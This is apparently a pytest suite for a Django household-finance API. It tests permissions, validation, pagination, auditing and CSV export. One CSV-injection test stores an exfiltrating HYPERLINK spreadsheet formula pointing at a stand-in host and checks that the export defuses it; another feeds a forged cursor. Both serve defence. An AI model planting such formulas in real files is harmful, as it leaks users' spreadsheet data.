import csv
import io
from datetime import date, timedelta
from decimal import Decimal

import pytest
from asgiref.sync import async_to_sync
from django.utils import timezone

from conftest import CategoriaFactory, CuentaFactory, HogarFactory, MovimientoFactory
from core.models import RegistroAuditoria
from finanzas.models import Comercio, Movimiento, Presupuesto

pytestmark = pytest.mark.django_db


@pytest.fixture
def escenario(hogar_con_roles):
    hogar, roles = hogar_con_roles
    cuenta = CuentaFactory(hogar=hogar, nombre="Común")
    comida = CategoriaFactory(hogar=hogar, nombre="Comida")
    super_ = CategoriaFactory(hogar=hogar, nombre="Súper", padre=comida)
    return hogar, roles, cuenta, comida, super_


def url(hogar, recurso="movimientos"):
    return f"/api/v1/hogares/{hogar.pk}/{recurso}/"


@pytest.mark.parametrize(
    "rol, metodo, esperado",
    [
        ("lector", "get", 200),
        ("lector", "post", 403),
        ("miembro", "post", 201),
        ("miembro", "delete", 403),
        ("admin", "delete", 204),
        ("ajeno", "get", 404),
    ],
)
def test_matriz_permisos_movimientos(cliente, escenario, rol, metodo, esperado):
    hogar, roles, cuenta, comida, _ = escenario
    c = cliente(roles[rol])
    if metodo == "get":
        r = c.get(url(hogar))
    elif metodo == "post":
        r = c.post(url(hogar), {"fecha": "2026-10-01", "importe": "-12.50", "concepto": "Pan", "cuenta": cuenta.pk})
    else:
        m = MovimientoFactory(cuenta=cuenta)
        r = c.delete(f"{url(hogar)}{m.pk}/")
    assert r.status_code == esperado, getattr(r, "data", None)


def test_no_se_puede_usar_categoria_de_otro_hogar(cliente, escenario):
    hogar, roles, cuenta, *_ = escenario
    ajena = CategoriaFactory(hogar=HogarFactory())
    r = cliente(roles["miembro"]).post(
        url(hogar),
        {"fecha": "2026-10-01", "importe": "-5", "concepto": "x", "cuenta": cuenta.pk, "categoria": ajena.pk},
    )
    assert r.status_code == 400 and "categoria" in r.json()["errors"]


def test_validaciones_y_formato_de_error(cliente, escenario):
    hogar, roles, cuenta, *_ = escenario
    manana = (timezone.localdate() + timedelta(days=1)).isoformat()
    r = cliente(roles["miembro"]).post(
        url(hogar), {"fecha": manana, "importe": "0", "concepto": "", "cuenta": cuenta.pk}
    )
    assert r.status_code == 400
    assert set(r.json()["errors"]) == {"fecha", "importe", "concepto"}


def test_crear_reconoce_comercio_y_audita(cliente, escenario):
    hogar, roles, cuenta, *_ = escenario
    Comercio.objects.create(hogar=hogar, nombre="Mercadona")
    r = cliente(roles["miembro"]).post(
        url(hogar),
        {
            "fecha": "2026-10-01",
            "importe": "-30",
            "concepto": "MERCADONA SA 0042",
            "cuenta": cuenta.pk,
            "etiquetas": ["Casa ", "casa", "Mes"],
        },
    )
    assert r.status_code == 201
    assert r.json()["comercio"]["nombre"] == "Mercadona"
    assert r.json()["etiquetas"] == ["casa", "mes"]
    assert RegistroAuditoria.objects.filter(accion="crear", usuario=roles["miembro"]).count() == 1


def test_si_falla_la_auditoria_no_se_guarda_el_cambio(cliente, escenario, monkeypatch):
    hogar, roles, cuenta, *_ = escenario
    pan = MovimientoFactory(cuenta=cuenta, concepto="Pan")

    def auditoria_caida(*args, **kwargs):
        raise RuntimeError("auditoría caída")

    monkeypatch.setattr("finanzas.api.views.registrar", auditoria_caida)
    c = cliente(roles["miembro"])
    nuevo = {"fecha": "2026-10-01", "importe": "-5", "concepto": "Leche", "cuenta": cuenta.pk}
    assert c.post(url(hogar), nuevo).status_code == 500
    cambio = {"concepto": "Pan integral"}
    assert c.patch(f"{url(hogar)}{pan.pk}/", cambio, headers={"If-Match": f'"{pan.version}"'}).status_code == 500
    # perform_create y perform_update son atómicos: sin su registro de auditoría, el cambio no queda
    assert list(Movimiento.objects.values_list("concepto", flat=True)) == ["Pan"]


def test_filtros_categoria_padre_incluye_hijas_y_tipo(cliente, escenario):
    hogar, roles, cuenta, comida, super_ = escenario
    MovimientoFactory(cuenta=cuenta, categoria=comida, importe=Decimal("-1"))
    MovimientoFactory(cuenta=cuenta, categoria=super_, importe=Decimal("-2"))
    MovimientoFactory(cuenta=cuenta, importe=Decimal("100"))
    c = cliente(roles["lector"])
    assert len(c.get(url(hogar), {"categoria": comida.pk}).json()["results"]) == 2
    assert len(c.get(url(hogar), {"tipo": "ingreso"}).json()["results"]) == 1
    assert len(c.get(url(hogar), {"sin_categoria": "true"}).json()["results"]) == 1


def test_paginacion_por_cursor_y_ordenacion(cliente, escenario):
    hogar, roles, cuenta, *_ = escenario
    for i in range(60):
        MovimientoFactory(cuenta=cuenta, fecha=date(2026, 1, 1) + timedelta(days=i))
    c = cliente(roles["lector"])
    p1 = c.get(url(hogar)).json()
    assert len(p1["results"]) == 50 and p1["next"] and "cursor=" in p1["next"]
    p2 = c.get(p1["next"]).json()
    assert len(p2["results"]) == 10
    assert p1["results"][0]["fecha"] == "2026-03-01"  # el más reciente primero
    por_importe = c.get(url(hogar), {"ordering": "importe"}).json()
    assert "count" in por_importe  # con ordering: paginación numérica


def test_cursor_con_empates_de_fecha_sin_repetidos_aunque_entren_filas(cliente, escenario):
    # Una importación: 120 movimientos del MISMO día. El cursor desempata por id (keyset, sin offset)
    hogar, roles, cuenta, *_ = escenario
    dia = date(2026, 1, 15)
    MovimientoFactory.create_batch(120, cuenta=cuenta, fecha=dia)
    c = cliente(roles["lector"])
    p1 = c.get(url(hogar)).json()
    MovimientoFactory.create_batch(5, cuenta=cuenta, fecha=dia)  # entran mientras se pagina: van delante
    p2 = c.get(p1["next"]).json()
    p3 = c.get(p2["next"]).json()
    ids = [m["id"] for p in (p1, p2, p3) for m in p["results"]]
    assert len(ids) == 120 and len(set(ids)) == 120  # ni repetidos ni perdidos
    assert p3["next"] is None
    atras = c.get(p2["previous"]).json()  # y hacia atrás, la misma página 1
    assert [m["id"] for m in atras["results"]] == [m["id"] for m in p1["results"]]
    assert c.get(url(hogar), {"cursor": "no-es-un-cursor"}).status_code == 404
    import base64  # json.loads acepta Infinity: un id que no cabe en un entero tampoco es un 500

    infinito = base64.urlsafe_b64encode(b'{"p": ["2026-01-15", Infinity], "r": false}').decode()
    assert c.get(url(hogar), {"cursor": infinito}).status_code == 404


def test_listado_consultas_constantes(cliente, escenario, django_assert_num_queries):
    hogar, roles, cuenta, comida, _ = escenario
    c = cliente(roles["lector"])
    MovimientoFactory.create_batch(3, cuenta=cuenta, categoria=comida)
    # La primera petición del proceso consulta además el ContentType de Movimiento (para los adjuntos) y lo
    # guarda en la caché de ContentType: se hace antes de medir, para que la cuenta no dependa del orden de los tests.
    c.get(url(hogar))
    with django_assert_num_queries(2) as capturadas:  # membresía + movimientos
        c.get(url(hogar))
    MovimientoFactory.create_batch(30, cuenta=cuenta, categoria=comida)
    with django_assert_num_queries(len(capturadas)):
        c.get(url(hogar))


def test_recategorizar_en_bloque_solo_del_hogar(cliente, escenario):
    hogar, roles, cuenta, comida, _ = escenario
    mios = MovimientoFactory.create_batch(3, cuenta=cuenta, revisado=False)
    ajeno = MovimientoFactory()
    r = cliente(roles["miembro"]).post(
        f"{url(hogar)}recategorizar/", {"ids": [m.pk for m in mios] + [ajeno.pk], "categoria": comida.pk}
    )
    assert r.json() == {"actualizados": 3}
    ajeno.refresh_from_db()
    assert ajeno.categoria_id is None
    auditados = RegistroAuditoria.objects.filter(accion="modificar", usuario=roles["miembro"])
    assert sorted(int(r.object_id) for r in auditados) == sorted(m.pk for m in mios)


def leer(respuesta) -> bytes:
    """El CSV es un generador ASÍNCRONO (va en streaming con ASGI): el cliente de test es síncrono, así que se recorre
    en un bucle de eventos aparte. thread_sensitive=True lo devuelve a este hilo: la misma conexión y transacción."""

    async def todo():
        return b"".join([trozo async for trozo in respuesta.streaming_content])

    return async_to_sync(todo)()


def test_exportar_csv(cliente, escenario):
    hogar, roles, cuenta, comida, _ = escenario
    MovimientoFactory(cuenta=cuenta, concepto="Pan", importe=Decimal("-1.20"), categoria=comida, etiquetas=["casa"])
    r = cliente(roles["lector"]).get(f"{url(hogar)}exportar/")
    contenido = leer(r).decode()
    assert r["Content-Type"].startswith("text/csv")
    assert "Pan;-1,20;Común;Comida;casa" in contenido


def test_exportar_csv_sin_formulas(cliente, escenario):
    """CSV injection: un concepto del banco que empieza por "=" se abre como texto, no como fórmula."""
    hogar, roles, cuenta, *_ = escenario
    concepto = '=HYPERLINK("https://ejemplo.test/?d="&A2;"Ver")'
    MovimientoFactory(cuenta=cuenta, concepto=concepto, importe=Decimal("-12.50"), etiquetas=["@casa", "viaje"])
    r = cliente(roles["lector"]).get(f"{url(hogar)}exportar/")
    filas = list(csv.reader(io.StringIO(leer(r).decode()), delimiter=";"))
    assert filas[1][1:] == ["'" + concepto, "-12,50", "Común", "", "'@casa,viaje"]  # el importe, sin apóstrofo


def test_presupuesto_con_gastado_incluye_subcategorias(cliente, escenario):
    hogar, roles, cuenta, comida, super_ = escenario
    Presupuesto.objects.create(hogar=hogar, categoria=comida, mes=date(2026, 10, 1), importe=Decimal("100"))
    MovimientoFactory(cuenta=cuenta, categoria=comida, fecha=date(2026, 10, 5), importe=Decimal("-20"))
    MovimientoFactory(cuenta=cuenta, categoria=super_, fecha=date(2026, 10, 31), importe=Decimal("-30"))
    MovimientoFactory(cuenta=cuenta, categoria=super_, fecha=date(2026, 11, 1), importe=Decimal("-99"))
    r = cliente(roles["lector"]).get(url(hogar, "presupuestos"), {"mes": "2026-10"})
    assert r.json()[0]["gastado"] == "-50.00" and r.json()[0]["porcentaje"] == 50


def test_presupuestos_con_un_mes_mal_escrito_es_400(cliente, escenario):
    # Sin validar, "octubre" llegaba al ORM como fecha y era un 500
    hogar, roles, *_ = escenario
    r = cliente(roles["lector"]).get(url(hogar, "presupuestos"), {"mes": "octubre"})
    assert r.status_code == 400 and "mes" in r.json()["errors"]


def test_saldo_de_cuentas_y_reordenar_categorias(cliente, escenario):
    hogar, roles, cuenta, comida, super_ = escenario
    MovimientoFactory(cuenta=cuenta, importe=Decimal("1000"))
    MovimientoFactory(cuenta=cuenta, importe=Decimal("-250.5"))
    assert cliente(roles["lector"]).get(url(hogar, "cuentas")).json()[0]["saldo"] == "749.50"
    r = cliente(roles["miembro"]).post(f"{url(hogar, 'categorias')}reordenar/", {"ids": [super_.pk, comida.pk]})
    assert r.status_code == 204
    super_.refresh_from_db()
    assert super_.orden == 0
    assert Movimiento.objects.count() == 2


def errores(r) -> dict:
    assert r.status_code == 400, r.content
    return r.json()["errors"]


def test_presupuesto_con_importe_mayor_que_cero(cliente, escenario):
    hogar, roles, _, comida, _ = escenario
    r = cliente(roles["admin"]).post(
        url(hogar, "presupuestos"), {"categoria": comida.pk, "mes": "2026-10-01", "importe": "0"}
    )
    assert errores(r) == {"importe": ["El importe debe ser mayor que cero."]}


def test_un_presupuesto_por_categoria_y_mes(cliente, escenario):
    hogar, roles, _, comida, super_ = escenario
    Presupuesto.objects.create(hogar=hogar, categoria=comida, mes=date(2026, 10, 1), importe=Decimal("10"))
    c = cliente(roles["admin"])
    r = c.post(url(hogar, "presupuestos"), {"categoria": comida.pk, "mes": "2026-10-15", "importe": "20"})
    assert errores(r) == {"categoria": ["Ya hay un presupuesto de esta categoría para ese mes."]}
    otro = Presupuesto.objects.create(hogar=hogar, categoria=super_, mes=date(2026, 10, 1), importe=Decimal("5"))
    assert "categoria" in errores(c.patch(f"{url(hogar, 'presupuestos')}{otro.pk}/", {"categoria": comida.pk}))
    assert c.patch(f"{url(hogar, 'presupuestos')}{otro.pk}/", {"importe": "6"}).status_code == 200  # él mismo no cuenta


def test_nombre_de_cuenta_unico_en_el_hogar(cliente, escenario):
    hogar, roles, cuenta, *_ = escenario
    CuentaFactory(hogar=HogarFactory(), nombre="Tarjeta")  # en otro hogar no choca
    c = cliente(roles["admin"])
    assert errores(c.post(url(hogar, "cuentas"), {"nombre": "Común"})) == {
        "nombre": ["Ya hay una cuenta con ese nombre."]
    }
    assert c.post(url(hogar, "cuentas"), {"nombre": "Tarjeta"}).status_code == 201
    assert c.patch(f"{url(hogar, 'cuentas')}{cuenta.pk}/", {"nombre": "Común"}).status_code == 200


def test_nombre_de_categoria_unico_en_su_nivel(cliente, escenario):
    hogar, roles, _, comida, _ = escenario
    c = cliente(roles["miembro"])
    assert errores(c.post(url(hogar, "categorias"), {"nombre": "Comida"})) == {
        "nombre": ["Ya hay una categoría con ese nombre en este nivel."]
    }
    assert "nombre" in errores(c.post(url(hogar, "categorias"), {"nombre": "Súper", "padre": comida.pk}))
    assert c.post(url(hogar, "categorias"), {"nombre": "Súper"}).status_code == 201  # en la raíz no hay otra


def test_color_de_categoria_en_formato_hexadecimal(cliente, escenario):
    hogar, roles, _, comida, _ = escenario
    c = cliente(roles["miembro"])
    r = c.post(url(hogar, "categorias"), {"nombre": "Ropa", "color": "rojo"})
    assert errores(r) == {"color": ["El color debe tener el formato #rrggbb."]}
    assert c.patch(f"{url(hogar, 'categorias')}{comida.pk}/", {"color": "#FF9800"}).status_code == 200


def test_borrar_una_cuenta_con_movimientos(cliente, escenario):
    hogar, roles, cuenta, *_ = escenario
    MovimientoFactory(cuenta=cuenta)
    c = cliente(roles["admin"])
    r = c.delete(f"{url(hogar, 'cuentas')}{cuenta.pk}/")
    assert r.status_code == 409
    assert r.json()["type"] == "cuenta_con_movimientos" and r.json()["title"].startswith("La cuenta tiene movimientos")
    vacia = CuentaFactory(hogar=hogar, nombre="Vacía")
    assert c.delete(f"{url(hogar, 'cuentas')}{vacia.pk}/").status_code == 204


def test_borrar_un_hogar_con_movimientos(cliente, escenario):
    hogar, roles, cuenta, *_ = escenario
    MovimientoFactory(cuenta=cuenta)
    # RESTRICT (y no PROTECT): la cuenta no se borra sola, pero sí con su hogar, que se lleva también sus movimientos
    assert cliente(roles["admin"]).delete(f"/api/v1/hogares/{hogar.pk}/").status_code == 204
    assert not Movimiento.objects.filter(hogar_id=hogar.pk).exists()


def test_jerarquia_de_categorias_de_dos_niveles(cliente, escenario):
    hogar, roles, _, comida, super_ = escenario
    ocio = CategoriaFactory(hogar=hogar, nombre="Ocio")
    c = cliente(roles["miembro"])
    cats = url(hogar, "categorias")
    assert errores(c.patch(f"{cats}{ocio.pk}/", {"padre": ocio.pk})) == {
        "padre": ["Una categoría no puede ser su propia madre."]
    }
    assert errores(c.patch(f"{cats}{comida.pk}/", {"padre": ocio.pk})) == {  # Ocio › Comida › Súper
        "padre": ["Una categoría con subcategorías no puede colgar de otra."]
    }
    assert errores(c.post(cats, {"nombre": "Fruta", "padre": super_.pk})) == {
        "padre": ["Solo se permiten dos niveles de categorías."]
    }
    assert c.patch(f"{cats}{super_.pk}/", {"padre": ocio.pk}).status_code == 200  # una hoja sí cambia de madre


def test_crear_un_presupuesto_devuelve_lo_gastado(cliente, escenario):
    hogar, roles, cuenta, comida, super_ = escenario
    MovimientoFactory(cuenta=cuenta, categoria=super_, fecha=date(2026, 10, 3), importe=Decimal("-25"))
    r = cliente(roles["admin"]).post(
        url(hogar, "presupuestos"), {"categoria": comida.pk, "mes": "2026-10-20", "importe": "100"}
    )
    assert r.status_code == 201
    assert (r.json()["mes"], r.json()["gastado"], r.json()["porcentaje"]) == ("2026-10-01", "-25.00", 25)


def test_borrar_una_categoria_es_del_administrador_y_queda_en_la_auditoria(cliente, escenario):
    """Borrar una raíz borra sus hijas y sus presupuestos (CASCADE): como borrar un presupuesto, solo admin."""
    hogar, roles, _, comida, _ = escenario
    Presupuesto.objects.create(hogar=hogar, categoria=comida, mes=date(2026, 10, 1), importe=Decimal("300"))
    assert cliente(roles["miembro"]).delete(f"{url(hogar, 'categorias')}{comida.pk}/").status_code == 403
    assert Presupuesto.objects.filter(categoria=comida).exists()
    assert cliente(roles["admin"]).delete(f"{url(hogar, 'categorias')}{comida.pk}/").status_code == 204
    assert RegistroAuditoria.objects.filter(accion="borrar", object_id=str(comida.pk), usuario=roles["admin"]).exists()


def test_la_fecha_futura_es_la_del_hogar_y_no_la_del_servidor(cliente, escenario):
    """El 29 de octubre a las 23:30 en Madrid ya es 30 en Auckland: allí, un gasto del 30 no es futuro."""
    import time_machine

    hogar, roles, cuenta, *_ = escenario
    hogar.zona_horaria = "Pacific/Auckland"
    hogar.save()
    cuerpo = {"fecha": "2026-10-30", "importe": "-3", "concepto": "Café", "cuenta": cuenta.pk}
    with time_machine.travel("2026-10-29 22:30+00:00", tick=False):  # 23:30 en Madrid; 11:30 del 30 en Auckland
        assert cliente(roles["miembro"]).post(url(hogar), cuerpo).status_code == 201
        hogar.zona_horaria = "America/Mexico_City"  # allí aún es el 29 por la tarde: el 30 es futuro
        hogar.save()
        r = cliente(roles["miembro"]).post(url(hogar), cuerpo)
        assert r.status_code == 400 and "fecha" in r.json()["errors"]


def test_ordenar_por_importe_desempata_por_id(cliente, escenario):
    """Diez suscripciones de 13 €: sin desempate, con paginación por número, una saldría en dos páginas o en ninguna."""
    hogar, roles, cuenta, *_ = escenario
    ids = [MovimientoFactory(cuenta=cuenta, importe=Decimal("-13.00")).pk for _ in range(10)]
    r = cliente(roles["lector"]).get(url(hogar), {"ordering": "importe", "page_size": 4}).json()
    vistos = [m["id"] for m in r["results"]]
    assert vistos == sorted(ids, reverse=True)[:4]  # el desempate: -id, como el orden por defecto
